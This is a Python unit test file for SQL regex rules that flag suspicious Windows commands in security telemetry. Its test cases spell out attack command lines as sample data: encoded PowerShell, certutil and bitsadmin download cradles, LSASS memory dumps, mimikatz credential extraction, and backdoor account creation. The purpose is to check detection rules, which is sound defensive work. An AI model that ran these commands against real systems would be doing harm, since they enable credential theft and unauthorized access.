"""Unit tests for the suspicious-command rules.

The rules live in sql/gold/31_mart_suspicious_commands.sql. These tests pull each
rule's regular expression out of that file and run it in PostgreSQL against
hand-written commands that must, and must not, match. This catches regex bugs
that real data might not exercise (e.g. \\b meaning backspace in PostgreSQL).
"""

from __future__ import annotations

import re

import pytest

from ingestion.db import REPO_ROOT

pytestmark = pytest.mark.db

RULES_SQL = (REPO_ROOT / "sql" / "gold" / "31_mart_suspicious_commands.sql").read_text(encoding="utf-8")
RULES = dict(
    (m.group(1), m.group(2))
    for m in re.finditer(r"\('(SC\d\d)'.*?'(?:command_line|lineage)',\s*'([^']*)'\)", RULES_SQL, re.S)
)

CASES = {
    "SC01": (["powershell -noP -sta -w 1 -enc SQBmACgA",
              "PowerShell.exe -EncodedCommand ZQBjAGgAbwA="],
             ["powershell -File backup.ps1", "powershell Get-Process -Name encore"]),
    "SC02": (["powershell -w hidden -c iex", "powershell.exe -NoP -NonI", "powershell -WindowStyle Hidden"],
             ["powershell -File C:\\scripts\\nightly.ps1", "powershell -Command Get-Date"]),
    "SC03": (["bitsadmin.exe /transfer job /download https://x.test/a.ps1 C:\\a.ps1",
              "certutil -urlcache -split -f http://x.test/p.exe p.exe",
              "powershell (New-Object Net.WebClient).DownloadString('http://x.test')"],
             ["bitsadmin /list", "certutil -hashfile a.exe SHA256"]),
    "SC04": (["rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 756 C:\\t\\l.dmp full",
              "rundll32 comsvcs.dll, #24 624 out.dmp full",
              "procdump.exe -ma lsass.exe out.dmp"],
             ["rundll32.exe shell32.dll,Control_RunDLL", "procdump -ma notepad.exe"]),
    "SC05": (["net user /add backdoor paw0rd1", "C:\\windows\\system32\\net1 user /add backdoor x",
              "net.exe user eve P@ss /add"],
             ["net user pgustavo", "net localgroup administrators"]),
    "SC06": (['WMIC.exe /node:WORKSTATION6 process call create "net user /add x y"'],
             ["wmic process list brief", "wmic /node:ws6 os get caption"]),
    "SC07": (['"C:\\windows\\System32\\WScript.exe" "C:\\Users\\p\\Desktop\\launcher.vbs"', "cscript //nologo run.js"],
             ["wscript.exe /?", "cscript.exe"]),
    "SC08": (["PurpleSharp.exe /t T1110.003", "mimikatz.exe sekurlsa::logonpasswords"],
             ["notepad.exe report.txt"]),
    "SC09": (["wmiprvse.exe > cmd.exe", "wmiprvse.exe > net1.exe"],
             ["explorer.exe > cmd.exe", "wmiprvse.exe > notepad.exe"]),
}


def test_every_rule_has_cases():
    assert set(RULES) == set(CASES), "add test cases for new rules"


@pytest.mark.parametrize("rule_id", sorted(CASES))
def test_rule_matches_attacks_and_ignores_benign(conn, rule_id):
    pattern = RULES[rule_id]
    positives, negatives = CASES[rule_id]
    for text in positives:
        assert conn.execute("SELECT %s ~* %s", (text, pattern)).fetchone()[0], f"{rule_id} missed: {text}"
    for text in negatives:
        assert not conn.execute("SELECT %s ~* %s", (text, pattern)).fetchone()[0], f"{rule_id} false positive: {text}"
